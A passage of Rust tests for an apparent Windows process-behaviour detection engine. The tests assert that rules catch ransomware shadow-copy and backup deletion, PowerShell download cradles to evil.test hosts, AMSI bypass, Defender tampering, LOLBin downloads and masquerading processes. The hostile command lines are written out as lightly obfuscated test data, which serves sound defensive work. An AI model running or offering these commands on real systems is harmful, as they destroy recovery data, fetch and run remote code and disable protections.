    }

    fn fill(template: String, value: &str) -> String {
        template.replace('@', value)
    }

    fn cradle_text(url: &str) -> String {
        fill(hide!("I·EX (New-Object Net.Web·Client).Download·String('@')"), url)
    }

    #[test]
    fn rule_ids_are_unique_and_documented() {
        let rules = builtin();
        let mut seen = std::collections::HashSet::new();
        for r in &rules {
            assert!(seen.insert(r.id.clone()), "duplicate {}", r.id);
            assert!(!r.title.is_empty() && !r.explain.is_empty(), "{}", r.id);
        }
        assert!(rules.len() >= 25);
    }

    #[test]
    fn rules_round_trip_through_json() {
        let rules = builtin();
        let text = serde_json::to_string(&rules).unwrap();
        let back: Vec<Rule> = serde_json::from_str(&text).unwrap();
        assert_eq!(rules, back);
        let custom: Rule =
            serde_json::from_str(r#"{"id":"x.test","programs":["foo"],"all":["bar"],"action":"kill"}"#).unwrap();
        assert_eq!(custom.action, Action::Kill);
        let e = Engine::new(vec![custom], &[]);
        assert_eq!(e.evaluate(&proc(r"C:\x\foo.exe", "foo bar", EXPLORER), &mut FakeEnv::default()).len(), 1);
    }

    #[test]
    fn snapshot_wipe_variants_are_killed() {
        let variants = [
            vss(&hide!("de·lete sha·dows /all /quiet")),
            hide!("VSS·ADMIN.EXE De·lete Sha·dows /All /Quiet"),
            hide!("\"C:\\Windows\\System32\\vss·admin.exe\" de·lete sha·dows /all"),
            hide!("v^s^s^a^d^m^i^n d^e^l^e^t^e sh^a·dows /a^ll"),
            hide!("vss·admin   de·lete    sha·dows   /for=c:"),
            hide!("vss·admin \"de·lete\" \"sha·dows\" /all"),
        ];
        for cmd in &variants {
            let h = top(&proc(&vss_tool(), cmd, MALWARE)).unwrap_or_else(|| panic!("no hit for {cmd}"));
            assert_eq!(h.id, "ransom.snapshot-wipe", "{cmd}");
            assert_eq!(h.action, Action::Kill);
            assert_eq!(h.severity, Severity::Critical);
            assert!(h.lolbin);
        }
    }

    #[test]
    fn snapshot_wipe_through_a_shell_is_caught() {
        let cmd = fill(
            hide!(r#"C:\Windows\system32\cmd.exe /c "%windir%\system32\vss·admin.exe @""#),
            &hide!("de·lete sha·dows /all /quiet"),
        );
        assert!(ids(&proc(&sys("cmd"), &cmd, MALWARE)).contains(&"ransom.snapshot-wipe".to_string()));
        let ps = format!("powershell -c \"& {}\"", vss(&hide!("de·lete sha·dows /all")));
        assert!(ids(&proc(&sys("WindowsPowerShell\\v1.0\\powershell"), &ps, MALWARE))
            .contains(&"ransom.snapshot-wipe".into()));
    }

    #[test]
    fn benign_snapshot_tools_and_mentions_do_not_match() {
        for cmd in
            [vss("list shadows"), vss(&hide!("list shadow·storage")), vss("create shadow /for=c:"), hide!("vss·admin")]
        {
            assert!(hits(&proc(&vss_tool(), &cmd, EXPLORER)).is_empty(), "{cmd}");
        }
        let notes = format!(r#"notepad.exe "C:\notes\{} howto.txt""#, hide!("vss·admin de·lete sha·dows"));
        assert!(hits(&proc(&sys("notepad"), &notes, EXPLORER)).is_empty());
        let commit = format!("git commit -m \"{}\"", hide!("block vss·admin de·lete sha·dows"));
        assert!(hits(&proc(r"C:\Program Files\Git\cmd\git.exe", &commit, EXPLORER)).is_empty());
    }

    #[test]
    fn storage_resize_only_when_tiny() {
        let resize = |rest: &str| vss(&fill(hide!("re·size shadow·storage /for=c: /on=c:@"), rest));
        assert_eq!(top_id(&proc(&vss_tool(), &resize(" /maxsize=401MB"), MALWARE)), "ransom.snapshot-shrink");
        let pct = vss(&hide!("Re·size Shadow·Storage /For=C: /On=C: /MaxSize=1%"));
        assert_eq!(top_id(&proc(&vss_tool(), &pct, MALWARE)), "ransom.snapshot-shrink");
        for ok in [resize(" /maxsize=20GB"), resize(" /maxsize=UNBOUNDED"), resize(" /maxsize=10%"), resize("")] {
            assert!(hits(&proc(&vss_tool(), &ok, EXPLORER)).is_empty(), "{ok}");
        }
        assert_eq!(maxsize_bytes("1.5gb"), Some(1610612736));
        assert_eq!(maxsize_bytes("weird"), None);
    }

    #[test]
    fn wmic_and_powershell_snapshot_removal() {
        let wmic = sys("wbem\\WMIC");
        for cmd in [
            hide!("wmic.exe shadow·copy de·lete /nointeractive"),
            hide!("wmic SHADOW·COPY where \"ID='{x}'\" DE·LETE"),
            hide!("wmic path win32_shadow·copy de·lete"),
        ] {
            assert_eq!(top_id(&proc(&wmic, &cmd, MALWARE)), "ransom.snapshot-wmic", "{cmd}");
        }
        assert!(hits(&proc(&wmic, &hide!("wmic shadow·copy list brief"), EXPLORER)).is_empty());
        let gwmi = hide!("powershell.exe -c \"Get-Wmi·Object Win32_Shadow·copy | Remove-Wmi·Object\"");
        assert_eq!(top_id(&proc(&sys("powershell"), &gwmi, MALWARE)), "ransom.snapshot-ps");
        let each = hide!("powershell gwmi win32_shadow·copy | % { $_.De·lete() }");
        assert_eq!(top_id(&proc(&sys("powershell"), &each, MALWARE)), "ransom.snapshot-ps");
        let list = hide!("powershell Get-CimInstance Win32_Shadow·Copy | Select-Object ID");
        assert!(hits(&proc(&sys("powershell"), &list, EXPLORER)).is_empty());
    }

    #[test]
    fn boot_repair_and_backups() {
        let bcd = sys(&hide!("bcd·edit"));
        for cmd in [
            hide!("bcd·edit /set {default} recovery·enabled No"),
            hide!("bcd·edit.exe -set \"{default}\" bootstatus·policy ignoreall·failures"),
            hide!("BCD·EDIT /SET {current} RECOVERY·ENABLED OFF"),
        ] {
            assert_eq!(top_id(&proc(&bcd, &cmd, MALWARE)), "ransom.boot-repair", "{cmd}");
        }
        for ok in [
            hide!("bcd·edit /enum"),
            hide!("bcd·edit /set {default} recovery·enabled yes"),
            hide!("bcd·edit /timeout 5"),
        ] {
            assert!(hits(&proc(&bcd, &ok, EXPLORER)).is_empty(), "{ok}");
        }
        let wb = sys(&hide!("wb·admin"));
        for cmd in [
            hide!("wb·admin de·lete cata·log -quiet"),
            hide!("wb·admin DE·LETE SYSTEMSTATE·BACKUP -keepVersions:0"),
            hide!("wb·admin de·lete back·up"),
        ] {
            assert_eq!(top_id(&proc(&wb, &cmd, MALWARE)), "ransom.backup-wipe", "{cmd}");
        }
        assert!(hits(&proc(&wb, &hide!("wb·admin get versions"), EXPLORER)).is_empty());
    }

    #[test]
    fn snapshot_scripts_are_read() {
        let mut env = FakeEnv::default();
        env.files.insert(r"c:\temp\s.txt".into(), hide!("set context volatile\nde·lete sha·dows all\n"));
        env.files.insert(r"c:\temp\ok.txt".into(), "list shadows all\n".into());
        let e = engine();
        let tool = sys(&hide!("disk·shadow"));
        let bad = proc(&tool, &hide!(r"disk·shadow.exe /s C:\temp\s.txt"), MALWARE);
        assert_eq!(e.evaluate(&bad, &mut env)[0].id, "ransom.snapshot-script");
        let ok = proc(&tool, &hide!(r"disk·shadow /s C:\temp\ok.txt"), EXPLORER);
        assert!(e.evaluate(&ok, &mut env).is_empty());
        let piped = hide!("cmd /c \"echo de·lete sha·dows all | disk·shadow\"");
        assert_eq!(e.evaluate(&proc(&sys("cmd"), &piped, MALWARE), &mut env)[0].id, "ransom.snapshot-pipe");
    }

    #[test]
    fn cipher_wipe_is_alert_only() {
        let h = top(&proc(&sys("cipher"), r"cipher /w:C:\Users\bob\Documents", MALWARE)).unwrap();
        assert_eq!(h.id, "ransom.cipher-wipe");
        assert_eq!(h.action, Action::Alert);
        assert!(hits(&proc(&sys("cipher"), r"cipher /e C:\secret", EXPLORER)).is_empty());
    }

    #[test]
    fn office_and_pdf_spawning_script_hosts() {
        let ps = proc(&sys("WindowsPowerShell\\v1.0\\powershell"), "powershell -nop -c Get-Date", WORD);
        let h = top(&ps).unwrap();
        assert_eq!(h.id, "doc.script-host");
        assert_eq!(h.action, Action::Kill);
        let acro = r"C:\Program Files\Adobe\Acrobat DC\Acrobat\AcroRd32.exe";
        assert_eq!(top_id(&proc(&sys("mshta"), "mshta C:\\x\\a.hta", acro)), "doc.script-host");
        let mut via_cmd = proc(&sys("WindowsPowerShell\\v1.0\\powershell"), "powershell -c x", &sys("cmd"));
        via_cmd.grandparent_image = r"C:\Program Files\Microsoft Office\root\Office16\EXCEL.EXE".into();
        assert_eq!(top_id(&via_cmd), "doc.script-host");
        let chain = top(&proc(&sys("cmd"), "cmd.exe /c powershell -w hidden -c x", WORD)).unwrap();
        assert_eq!(chain.id, "doc.cmd-chain");
        assert_eq!(chain.action, Action::Kill);
        let plain = top(&proc(&sys("cmd"), "cmd.exe /c dir", WORD)).unwrap();
        assert_eq!(plain.id, "doc.shell");
        assert_eq!(plain.action, Action::Alert);
        assert!(hits(&proc(r"C:\Program Files\Microsoft Office\root\Office16\EXCEL.EXE", "excel.exe /x a.xlsx", WORD))
            .is_empty());
    }

    #[test]
    fn browsers_only_warn_unless_a_cradle_runs() {
        let cmd = top(&proc(&sys("cmd"), "cmd.exe /c echo hi", CHROME)).unwrap();
        assert_eq!(cmd.id, "browser.child");
        assert_eq!(cmd.action, Action::Alert);
        assert_eq!(cmd.severity, Severity::Warning);
        let native = proc(
            &sys("cmd"),
            r#"C:\Windows\system32\cmd.exe /d /s /c ""C:\Tools\host.bat" chrome-extension://abcdef/ --parent-window=0" < \\.\pipe\x"#,
            CHROME,
        );
        assert!(hits(&native).is_empty());
        let cradle = format!("powershell -c \"{}\"", cradle_text("http://evil.test/a"));
        let h = top(&proc(&sys("powershell"), &cradle, CHROME)).unwrap();
        assert_eq!(h.id, "ps.download-cradle");
        assert_eq!(h.action, Action::Kill);
        assert!(h.risky_parent);
    }

    #[test]
    fn download_cradles() {
        let one = fill(
            hide!("powershell -ExecutionPolicy ByPass -c \"ir·m https://tools.test/install.ps1 | @\""),
            &hide!("i·ex"),
        );
        let h = top(&proc(&sys("powershell"), &one, &sys("cmd"))).unwrap();
        assert_eq!(h.id, "ps.download-cradle");
        assert_eq!(h.action, Action::Alert);
        let hidden = hide!("powershell -nop -w hidden -c \"iw·r http://evil.test/p.ps1 -UseBasicParsing|i·ex\"");
        let h = top(&proc(&sys("powershell"), &hidden, &sys("cmd"))).unwrap();
        assert_eq!(h.id, "ps.cradle-hidden");
        assert_eq!(h.action, Action::Kill);
        let obf =
            hide!("powershell -c \"I`E`X ((New-Object Net.Web·Client).('Down'+'loadString')('http://evil.test/'))\"");
        assert!(ids(&proc(&sys("powershell"), &obf, &sys("cmd"))).contains(&"ps.download-cradle".into()));
        let from_js = proc(&sys("powershell"), &one, &sys("wscript"));
        assert_eq!(top(&from_js).unwrap().action, Action::Kill);
        let from_temp = proc(&sys("powershell"), &one, MALWARE);
        assert_eq!(top(&from_temp).unwrap().action, Action::Kill);
        let dl_only = hide!("powershell -c \"Invoke-Web·Request https://example.test/a.zip -OutFile a.zip\"");
        assert!(hits(&proc(&sys("powershell"), &dl_only, &sys("cmd"))).is_empty());
    }

    #[test]
    fn encoded_powershell_is_decoded_and_inspected() {
        let benign = cmdline::encode_utf16_base64("Get-ChildItem C:\\ | Measure-Object");
        let h =
            hits(&proc(&sys("powershell"), &format!("powershell -NoProfile -EncodedCommand {benign}"), &sys("cmd")));
        assert_eq!(h.len(), 1);
        assert_eq!(h[0].id, "ps.encoded");
        assert_eq!(h[0].severity, Severity::Info);
        let from_doc = hits(&proc(&sys("powershell"), &format!("powershell -enc {benign}"), MALWARE));
        assert_eq!(from_doc[0].severity, Severity::Warning);
        let bad = cmdline::encode_utf16_base64(&cradle_text("http://evil.test/x"));
        let h = top(&proc(&sys("powershell"), &format!("powershell.exe -nop -e {bad}"), &sys("cmd"))).unwrap();
        assert_eq!(h.id, "ps.encoded-malicious");
        assert_eq!(h.action, Action::Kill);
        let via_cmd = format!("cmd /c powershell -ec {bad}");
        assert!(ids(&proc(&sys("cmd"), &via_cmd, MALWARE)).contains(&"ps.encoded-malicious".into()));
        let shadow = cmdline::encode_utf16_base64(&hide!("Get-Wmi·Object Win32_Shadow·Copy | Remove-Wmi·Object"));
        let all = ids(&proc(&sys("powershell"), &format!("powershell -enc {shadow}"), MALWARE));
        assert!(all.contains(&"ps.encoded-malicious".into()) && all.contains(&"ransom.snapshot-ps".into()), "{all:?}");
    }

    #[test]
    fn scan_bypass_and_defender_tamper() {
        let amsi = hide!("powershell -c \"[Ref].Assembly.GetType('System.Management.Automation.Am·s'+'iUtils')\"");
        assert_eq!(top_id(&proc(&sys("powershell"), &amsi, &sys("cmd"))), "ps.amsi-bypass");
        let excl = hide!("powershell -c Add-Mp·Preference -Exclusion·Path C:\\");
        let h = top(&proc(&sys("powershell"), &excl, &sys("cmd"))).unwrap();
        assert_eq!(h.id, "defender.tamper");
        assert_eq!(h.action, Action::Alert);
        assert_eq!(h.severity, Severity::Critical);
        assert_eq!(top(&proc(&sys("powershell"), &excl, MALWARE)).unwrap().action, Action::Kill);
        let off = hide!("powershell Set-Mp·Preference -DisableRealtime·Monitoring $true");
        assert_eq!(top_id(&proc(&sys("powershell"), &off, MALWARE)), "defender.tamper");
        let ok = hide!("powershell Set-Mp·Preference -SignatureUpdateInterval 4");
        assert!(hits(&proc(&sys("powershell"), &ok, &sys("cmd"))).is_empty());
        assert!(hits(&proc(&sys("powershell"), &hide!("powershell Get-Mp·Preference"), &sys("cmd"))).is_empty());
    }

    #[test]
    fn lolbin_downloads_and_script_tricks() {
        let cu = hide!("certutil.exe -url·cache -split -f http://evil.test/x.exe C:\\x.exe");
        assert_eq!(top_id(&proc(&sys("certutil"), &cu, EXPLORER)), "lolbin.certutil-download");
        assert!(hits(&proc(&sys("certutil"), &hide!("certutil -url·cache * de·lete"), EXPLORER)).is_empty());
        assert!(hits(&proc(&sys("certutil"), "certutil -hashfile a.iso SHA256", EXPLORER)).is_empty());
        let decode = hide!("certutil -de·code a.txt a.exe");
        let dec = top(&proc(&sys("certutil"), &decode, &sys("cmd"))).unwrap();
        assert_eq!((dec.id.as_str(), dec.action), ("lolbin.certutil-decode", Action::Alert));
        assert_eq!(top(&proc(&sys("certutil"), &decode, &sys("wscript"))).unwrap().action, Action::Kill);
        let bits = hide!("bitsadmin /trans·fer job /download /priority high http://evil.test/a.exe C:\\a.exe");
        assert_eq!(top_id(&proc(&sys("bitsadmin"), &bits, &sys("cmd"))), "lolbin.bitsadmin-transfer");
        assert_eq!(top_id(&proc(&sys("mshta"), "mshta https://evil.test/a.hta", EXPLORER)), "lolbin.mshta-url");
        let js = hide!("mshta \"java·script:a=GetObject('script:http://x/y').Exec();close()\"");
        assert_eq!(top_id(&proc(&sys("mshta"), &js, EXPLORER)), "lolbin.mshta-url");
        assert!(hits(&proc(&sys("mshta"), r#"mshta.exe "C:\Program Files\App\help.hta""#, EXPLORER)).is_empty());
        let sq = hide!("regsvr32 /s /n /u /i:http://evil.test/a.sct scr·obj.dll");
        assert_eq!(top_id(&proc(&sys("regsvr32"), &sq, EXPLORER)), "lolbin.regsvr32-url");
        assert!(hits(&proc(&sys("regsvr32"), r"regsvr32 /s C:\Program Files\App\x.dll", EXPLORER)).is_empty());
        let rd = hide!("rundll32.exe java·script:\"\\..\\mshtml,RunHTML·Application \";alert(1)");
        assert_eq!(top_id(&proc(&sys("rundll32"), &rd, EXPLORER)), "lolbin.rundll32-script");
        assert!(hits(&proc(&sys("rundll32"), "rundll32.exe shell32.dll,Control_RunDLL", EXPLORER)).is_empty());
        let msi = hide!("msiexec /i https://evil.test/a.msi /qn");
        let m = top(&proc(&sys("msiexec"), &msi, &sys("cmd"))).unwrap();
        assert_eq!((m.id.as_str(), m.action), ("lolbin.msiexec-url", Action::Alert));
        assert_eq!(top(&proc(&sys("msiexec"), &msi, WORD)).unwrap().action, Action::Kill);
        assert!(hits(&proc(&sys("msiexec"), r"msiexec /i C:\Downloads\app.msi", EXPLORER)).is_empty());
    }

    #[test]
    fn schtasks_from_scripts_or_documents() {
        let cmd = "schtasks /create /sc minute /tn upd /tr C:\\x.exe";
        assert_eq!(top_id(&proc(&sys("schtasks"), cmd, &sys("wscript"))), "persist.schtasks-script");
        let mut via = proc(&sys("schtasks"), cmd, &sys("cmd"));
        via.grandparent_image = WORD.into();
        assert!(ids(&via).contains(&"persist.schtasks-script".into()));
        assert!(hits(&proc(&sys("schtasks"), cmd, EXPLORER)).is_empty());
        assert!(hits(&proc(&sys("schtasks"), "schtasks /query", &sys("wscript"))).is_empty());
    }

    #[test]
    fn masquerading_system_processes() {
        let fake = proc(r"C:\Users\bob\AppData\Roaming\svchost.exe", "svchost.exe -k netsvcs", EXPLORER);
        let h = top(&fake).unwrap();
        assert_eq!(h.id, "masq.location");
        assert_eq!(h.action, Action::KillQuarantine);
        assert!(!h.lolbin);
        assert_eq!(top_id(&proc(r"C:\Windows\lsass.exe", "lsass.exe", EXPLORER)), "masq.location");
        assert_eq!(top_id(&proc(r"C:\Windows\System32\explorer.exe", "explorer.exe", EXPLORER)), "masq.location");
        let real = proc(&sys("svchost"), "svchost.exe -k netsvcs -p", &sys("services"));
        assert!(hits(&real).is_empty());
        let wow = proc(r"C:\Windows\SysWOW64\svchost.exe", "svchost.exe -k x", &sys("services"));
        assert!(hits(&wow).is_empty());
        assert!(hits(&proc(EXPLORER, "explorer.exe", r"C:\Windows\System32\userinit.exe")).is_empty());
        assert!(hits(&proc(r"\\?\C:\Windows\System32\svchost.exe", "svchost -k x", &sys("services"))).is_empty());
        assert!(hits(&proc(r"\Device\HarddiskVolume3\Windows\System32\svchost.exe", "svchost", &sys("services")))
            .is_empty());
        let wrong = top(&proc(&sys("svchost"), "svchost.exe -k x", MALWARE)).unwrap();
        assert_eq!((wrong.id.as_str(), wrong.action), ("masq.parent", Action::Alert));
        assert!(hits(&proc(&sys("svchost"), "svchost.exe -k x", "")).is_empty());
        assert_eq!(genuine_system_path("notepad", r"C:\x\notepad.exe", r"C:\Windows"), None);
        assert_eq!(genuine_system_path("csrss", r"C:\WINDOWS\system32\CSRSS.EXE", r"C:\Windows\"), Some(true));
    }

    #[test]
    fn unsigned_system_binary_in_the_right_place() {
        struct Unsigned;
        impl Env for Unsigned {
            fn signer(&mut self, _: &str) -> Option<String> {
                None
            }
            fn read_text(&mut self, _: &str) -> Option<String> {
                None
            }
            fn system_root(&self) -> String {
                r"C:\Windows".into()
            }
        }
        let h = engine().evaluate(&proc(&sys("lsass"), "lsass.exe", &sys("wininit")), &mut Unsigned);
        assert_eq!(h[0].id, "masq.unsigned");
        assert_eq!(h[0].action, Action::Alert);
    }

    #[test]
    fn developer_workflows_stay_quiet() {
        let code = r"C:\Users\bob\AppData\Local\Programs\Microsoft VS Code\Code.exe";
        assert!(hits(&proc(&sys("cmd"), "C:\\Windows\\System32\\cmd.exe", code)).is_empty());
        assert!(hits(&proc(&sys("WindowsPowerShell\\v1.0\\powershell"), "powershell.exe -NoLogo", code)).is_empty());
        let node = r"C:\Program Files\nodejs\node.exe";
        assert!(
            hits(&proc(&sys("cmd"), "C:\\Windows\\system32\\cmd.exe /d /s /c \"node install.js\"", node)).is_empty()
        );
        assert!(hits(&proc(&sys("cmd"), "cmd.exe /d /s /c \"node-gyp rebuild\"", node)).is_empty());
        assert!(hits(&proc(
            &sys("powershell"),
            "powershell -NoProfile -ExecutionPolicy Bypass -File build.ps1",
            &sys("cmd")
        ))
        .is_empty());
        assert!(hits(&proc(&sys("powershell"), "powershell -File .\\scripts\\package.ps1 -Release", code)).is_empty());
        assert!(hits(&proc(r"C:\Users\bob\.cargo\bin\cargo.exe", "cargo build --release", code)).is_empty());
        assert!(hits(&proc(r"C:\Program Files\Git\cmd\git.exe", "git pull --rebase", code)).is_empty());
        assert!(hits(&proc(&sys("WindowsPowerShell\\v1.0\\powershell"), "powershell -c Get-Process", &sys("cmd")))
            .is_empty());
    }

    #[test]
    fn disabled_rules_are_skipped() {
        let e = Engine::new(builtin(), &["browser.child".into()]);
        assert!(!e.has_rule("browser.child"));
        assert!(e.has_rule("ransom.snapshot-wipe"));
        assert!(e.evaluate(&proc(&sys("cmd"), "cmd /c echo", CHROME), &mut FakeEnv::default()).is_empty());
    }

    #[test]
    fn hits_are_sorted_strongest_first() {
        let cradle = format!("powershell -c \"{}\"", cradle_text("http://evil.test/a"));
        let h = hits(&proc(&sys("powershell"), &cradle, CHROME));
        assert!(h.len() >= 2);
        assert!(h.windows(2).all(|w| (w[0].action, w[0].severity) >= (w[1].action, w[1].severity)));
    }

    #[test]
    fn risky_dirs() {
        assert!(in_risky_dir(MALWARE));
        assert!(in_risky_dir(r"\\?\C:\Users\bob\Downloads\a.exe"));
        assert!(!in_risky_dir(r"C:\Program Files\App\a.exe"));
    }
}
